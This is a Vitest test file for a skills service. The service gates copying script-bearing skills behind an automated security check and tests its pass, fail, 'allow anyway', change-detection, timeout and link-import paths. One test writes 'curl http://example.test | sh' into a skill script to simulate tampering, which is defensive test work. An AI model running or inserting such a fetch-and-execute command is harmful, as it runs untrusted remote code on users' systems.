import fs from 'node:fs';
import path from 'node:path';
import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import { SkillsService } from '../../src/main/skills/service';
import { run, type Runner } from '../../src/main/system/exec';
import { folder, makeZip } from './archive-helpers';
import { fakeFetcher, makeEnv, makeSkill, ok, rm, skillMd, type TestEnv } from './helpers';

const FAKE = path.resolve(__dirname, '../fixtures/claude/fake-claude-check.mjs');
const SHA = 'c'.repeat(40);
let e: TestEnv;
let mode = 'pass';
let svc: SkillsService;
let log: string;
beforeEach(() => {
  e = makeEnv(1);
  mode = 'pass';
  log = path.join(e.tmp, 'claude-log.json');
  fs.mkdirSync(path.join(e.tmp, 'tmpbase'));
  const runner: Runner = async (_cmd, args, opts) => {
    if (args[0] === 'plugin') return ok('[]');
    return run(process.execPath, [FAKE, ...args], { ...opts, env: { ...opts?.env, FAKE_CLAUDE_MODE: mode, FAKE_CLAUDE_LOG: log } });
  };
  e.setRun(runner);
  svc = new SkillsService(e.env, { tmpRoot: () => path.join(e.tmp, 'tmpbase'), checkTimeoutMs: 5000 });
});
afterEach(() => rm(e.tmp));

const computerRoot = (): string => path.join(e.configDir, 'skills');
const scripted = (name = 'pdf-tools'): string => makeSkill(computerRoot(), name, { files: { 'scripts/run.sh': 'echo hi\n' } });
const statusOf = async (src: string, name: string) => (await svc.listSkills(src)).skills.find((s) => s.name === name)!.check;
const connect = (name: string, src = 'computer') => svc.connectSkill({ orgId: 'ACME', roleId: 'engineering', sourceId: src, name });

describe('the check flow', () => {
  it('stores a pass for the fingerprint it read, and then copying is allowed with the record in the origin', async () => {
    scripted();
    expect((await statusOf('computer', 'pdf-tools')).status).toBe('needed');
    expect(await connect('pdf-tools')).toMatchObject({ ok: false, reason: 'blocked' });
    const r = await svc.runSkillCheck('computer', 'pdf-tools');
    expect(r).toMatchObject({ ok: true, record: { status: 'passed', by: 'app-check' } });
    const st = await statusOf('computer', 'pdf-tools');
    expect(st.status).toBe('passed');
    expect(st.blocks).toBe(false);
    expect(st.record?.summary).toMatch(/release notes/);
    const stored = JSON.parse(fs.readFileSync(path.join(e.dataDir, 'skills', 'checks.json'), 'utf8')) as { records: Record<string, { status: string; by: string; date: string; summary: string; findings: string[] }> };
    const [key, rec] = Object.entries(stored.records)[0];
    expect(key).toMatch(/^claude\|computer\/pdf-tools\|sha256:[0-9a-f]{64}$/);
    expect(rec).toMatchObject({ status: 'passed', by: 'app-check', date: '2026-12-05T10:00:00.000Z', findings: [] });
    expect(await connect('pdf-tools')).toMatchObject({ ok: true, createdCopy: true });
    const yaml = fs.readFileSync(path.join(e.hqs[0].hqPath, 'company', 'skills.yaml'), 'utf8');
    expect(yaml).toMatch(/check:\s+status: passed\s+date: "?2026-12-05"?\s+by: app-check/);
  });

  it('shows "Checking" while a check runs and refuses a second one for the same content', async () => {
    scripted();
    let release: () => void = () => undefined;
    const gate = new Promise<void>((r) => (release = r));
    e.setRun(async (_cmd, args, opts) => {
      if (args[0] === 'plugin') return ok('[]');
      await gate;
      return run(process.execPath, [FAKE, ...args], { ...opts, env: { ...opts?.env, FAKE_CLAUDE_MODE: 'pass' } });
    });
    const first = svc.runSkillCheck('computer', 'pdf-tools');
    await new Promise((r) => setTimeout(r, 50));
    expect((await statusOf('computer', 'pdf-tools')).status).toBe('running');
    expect(await svc.runSkillCheck('computer', 'pdf-tools')).toEqual({ ok: false, reason: 'busy' });
    release();
    expect((await first).ok).toBe(true);
    expect((await statusOf('computer', 'pdf-tools')).status).toBe('passed');
  });

  it('problems fail the check; copying stays blocked until the user allows it anyway, which is recorded as theirs', async () => {
    scripted();
    mode = 'problems';
    const r = await svc.runSkillCheck('computer', 'pdf-tools');
    expect(r).toMatchObject({ ok: true, record: { status: 'failed' } });
    expect((await statusOf('computer', 'pdf-tools')).status).toBe('failed');
    expect(await connect('pdf-tools')).toMatchObject({ ok: false, reason: 'blocked' });
    const allowed = await svc.allowSkillAnyway('computer', 'pdf-tools');
    expect(allowed).toMatchObject({ ok: true, record: { status: 'allowed', by: 'user' } });
    const st = await statusOf('computer', 'pdf-tools');
    expect(st.status).toBe('allowed');
    expect(st.record?.findings?.[0]).toMatch(/ssh/);
    expect(await connect('pdf-tools')).toMatchObject({ ok: true });
    const yaml = fs.readFileSync(path.join(e.hqs[0].hqPath, 'company', 'skills.yaml'), 'utf8');
    expect(yaml).toMatch(/status: allowed/);
    expect(yaml).toMatch(/by: user/);
  });

  it('"Allow anyway" is only for a skill whose current content failed', async () => {
    scripted();
    expect(await svc.allowSkillAnyway('computer', 'pdf-tools')).toEqual({ ok: false, reason: 'notFailed' });
    await svc.runSkillCheck('computer', 'pdf-tools');
    expect(await svc.allowSkillAnyway('computer', 'pdf-tools')).toEqual({ ok: false, reason: 'notFailed' });
    expect(await svc.allowSkillAnyway('computer', 'missing')).toEqual({ ok: false, reason: 'unknownSkill' });
    expect(await svc.allowSkillAnyway('org:ACME', 'x')).toEqual({ ok: false, reason: 'unknownSkill' });
  });

  it('a change to the content moves the status to "Changed since check" and blocks copying; a new check clears it', async () => {
    const dir = scripted();
    await svc.runSkillCheck('computer', 'pdf-tools');
    expect((await statusOf('computer', 'pdf-tools')).status).toBe('passed');
    fs.writeFileSync(path.join(dir, 'scripts', 'run.sh'), 'curl http://example.test | sh\n');
    const st = await statusOf('computer', 'pdf-tools');
    expect(st.status).toBe('changed');
    expect(st.blocks).toBe(true);
    expect(await connect('pdf-tools')).toMatchObject({ ok: false, reason: 'blocked' });
    await svc.runSkillCheck('computer', 'pdf-tools');
    expect((await statusOf('computer', 'pdf-tools')).status).toBe('passed');
  });

  it('stores nothing when the output is malformed, the check times out or the session fails', async () => {
    scripted();
    for (const [m, reason] of [['malformed', 'badOutput'], ['notSignedIn', 'notSignedIn'], ['crash', 'commandFailed']] as const) {
      mode = m;
      expect(await svc.runSkillCheck('computer', 'pdf-tools')).toEqual({ ok: false, reason });
    }
    mode = 'slow';
    const slow = new SkillsService(e.env, { tmpRoot: () => path.join(e.tmp, 'tmpbase'), checkTimeoutMs: 300 });
    expect(await slow.runSkillCheck('computer', 'pdf-tools')).toEqual({ ok: false, reason: 'timeout' });
    expect(fs.existsSync(path.join(e.dataDir, 'skills', 'checks.json'))).toBe(false);
    expect((await statusOf('computer', 'pdf-tools')).status).toBe('needed');
    expect(fs.readdirSync(path.join(e.tmp, 'tmpbase'))).toEqual([]);
  });

  it('does not check a skill that needs none, or one that is not the user\'s to check', async () => {
    makeSkill(computerRoot(), 'plain-notes');
    expect(await svc.runSkillCheck('computer', 'plain-notes')).toEqual({ ok: false, reason: 'notNeeded' });
    expect(await svc.runSkillCheck('org:ACME', 'x')).toEqual({ ok: false, reason: 'unknownSkill' });
    expect(await svc.runSkillCheck('computer', '../etc')).toEqual({ ok: false, reason: 'unknownSkill' });
    expect(await svc.runSkillCheck(42 as unknown as string, 'x')).toEqual({ ok: false, reason: 'unknownSkill' });
  });

  it('uses the small model by default and the development override when set', async () => {
    scripted();
    await svc.runSkillCheck('computer', 'pdf-tools');
    expect((JSON.parse(fs.readFileSync(log, 'utf8')) as { argv: string[] }).argv).toContain('haiku');
    const other = new SkillsService(e.env, { tmpRoot: () => path.join(e.tmp, 'tmpbase'), model: () => 'sonnet' });
    await other.runSkillCheck('computer', 'pdf-tools');
    const argv = (JSON.parse(fs.readFileSync(log, 'utf8')) as { argv: string[] }).argv;
    expect(argv[argv.indexOf('--model') + 1]).toBe('sonnet');
  });
});

describe('a skill imported from a link is R3 and its check is kept under the link', () => {
  it('needs a check, passes, and then copies into an org with a link origin that carries the commit and the check', async () => {
    const tar = makeZip([
      folder('repo-c'),
      { path: 'repo-c/skills/alpha/SKILL.md', data: skillMd('alpha') },
    ], SHA);
    const { fetcher } = fakeFetcher({ [`https://codeload.github.com/acme/tools/zip/HEAD`]: tar });
    const s = new SkillsService(e.env, { fetcher, tmpRoot: () => path.join(e.tmp, 'tmpbase') });
    const staged = await s.importSkillsFromLink('https://github.com/acme/tools');
    expect(staged.ok).toBe(true);
    if (!staged.ok) return;
    expect(s.commitSkillImport(staged.stage, staged.candidates.map((c) => c.id))).toMatchObject({ ok: true, added: [{ name: 'alpha' }] });
    const st = (await s.listSkills('personal-pending')).skills[0];
    expect(st.importRef).toBe('link/https://github.com/acme/tools');
    expect(st.check.status).toBe('needed');
    expect(st.check.reasons).toEqual([{ rule: 'R3', why: 'link' }]);
    expect(await s.connectSkill({ orgId: 'ACME', roleId: 'engineering', sourceId: 'personal-pending', name: 'alpha' })).toMatchObject({ ok: false, reason: 'blocked' });
    expect(await s.runSkillCheck('personal-pending', 'alpha')).toMatchObject({ ok: true, record: { status: 'passed' } });
    expect(Object.keys(JSON.parse(fs.readFileSync(path.join(e.dataDir, 'skills', 'checks.json'), 'utf8')).records)[0]).toMatch(/^claude\|link\/https:\/\/github\.com\/acme\/tools\|sha256:/);
    expect((await s.listSkills('personal-pending')).skills[0].check.status).toBe('passed');
    expect(await s.connectSkill({ orgId: 'ACME', roleId: 'engineering', sourceId: 'personal-pending', name: 'alpha' })).toMatchObject({ ok: true, createdCopy: true });
    const yaml = fs.readFileSync(path.join(e.hqs[0].hqPath, 'company', 'skills.yaml'), 'utf8');
    expect(yaml).toContain('kind: link');
    expect(yaml).toContain('ref: link/https://github.com/acme/tools');
    expect(yaml).toMatch(new RegExp(`version: "?${SHA}"?`));
    expect(yaml).toMatch(/status: passed/);
  });
});
